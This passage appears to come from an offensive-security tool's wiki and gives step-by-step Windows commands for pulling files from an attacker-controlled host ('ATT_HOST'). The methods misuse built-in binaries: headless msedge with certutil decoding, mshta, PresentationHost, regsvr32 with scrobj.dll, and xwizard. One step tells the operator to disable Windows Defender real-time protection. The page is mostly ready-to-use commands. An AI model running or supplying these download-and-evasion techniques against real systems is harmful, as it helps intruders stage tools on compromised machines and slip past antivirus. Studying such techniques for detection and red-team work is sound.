"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --headless --enable-logging --disable-gpu --dump-dom http://%ATT_HOST%:%ATT_PORT%/%RFILE%.b64.html > %CD%\%RFILE%.b64.html
```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] base64-decode file**

*(remove added HTML code (prepended; appended))*

```
certutil.exe -decode %CD%\%RFILE%.b64.html %CD%\%RFILE%
del %CD%\%RFILE%.b64.html && certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_msedge_-_noGUI_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_msedge_-_noGUI_-_2-2.jpg">
  </kbd>
</p>

## `mshta.exe` (HTTP; HTTPS)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * upon downloading, file's content will be displayed in notepad (popup window)
    * possible to save file, manually
  * downloaded file saved in `%LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\<RANDOM-8-CHAR-DIRECTORY>`
    * inconsistent with HTTPS (i.e. sometimes not saved; not further analyzed)
      * possible to save file via notepad popup window
  * HTTPS working with self-signed X.509 certificate (security alert window will popup; accept certificate)

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
mshta.exe http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

**NOTE**: if using HTTPS, replace `http` with `https`

*(wait for file to download)*

**4. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_mshta_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_mshta_-_2-2.jpg">
  </kbd>
</p>

## `PresentationHost.exe` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/dotnet/desktop/wpf/app-development/wpf-host-presentationhost-exe](https://learn.microsoft.com/en-us/dotnet/desktop/wpf/app-development/wpf-host-presentationhost-exe)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * multiple popup windows appear (related to Internet Explorer/Edge)
  * depending on the download scenario, downloaded file saved in one of following directories:
    * Edge's download directory
    * Internet Explorer's download directory
    * somewhere within `%LOCALAPPDATA%\Microsoft\Windows\INetCache\`
  * Internet Explorer process may hang
    * manually end all `iexplore.exe` processes
  * HTTPS working with self-signed X.509 certificate (accept it when Edge pops up)

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
PresentationHost.exe http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

*(wait for file to download)*

**NOTE**: if using HTTPS, replace `http` with `https`

**4. [CLIENT] move target file to current directory**

*(move file from download directory to current directory)*

```
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_PresentationHost_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_PresentationHost_-_2-2.jpg">
  </kbd>
</p>

## `regsvr32.exe` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/regsvr32](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/regsvr32)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * upon download, an error popup window will appear, which can be ignored (i.e. file successfully downloaded)
  * avoid downloading text files (appends some characters to file)
  * Windows Defender Antivirus' Real-time protection may block the download
    * if so, disable it
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] disable Windows Defender Antivirus' Real-time protection**

**4. [CLIENT] download file**

```
regsvr32.exe /u /n /s /i:http://%ATT_HOST%:%ATT_PORT%/%RFILE% scrobj.dll
```

**NOTE**: if using HTTPS, replace `http` with `https`

*(wait for file to download)*

**5. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_regsvr32_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_regsvr32_-_2-2.jpg">
  </kbd>
</p>

## `xwizard.exe` (HTTP; HTTPS)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * upon download, an error popup window will appear, which can be ignored (i.e. file successfully downloaded)
  * HTTPS NOT working with self-signed X.509 certificate (importing to certificate store not working; not further analyzed)

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
xwizard.exe RunWizard {7940acf8-60ba-4213-a7c3-f3b400ee266d} /z http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

**NOTE**: if using HTTPS, replace `http` with `https`

*(wait for file to download)*

**4. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_xwizard_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_xwizard_-_2-2.jpg">
  </kbd>
</p>
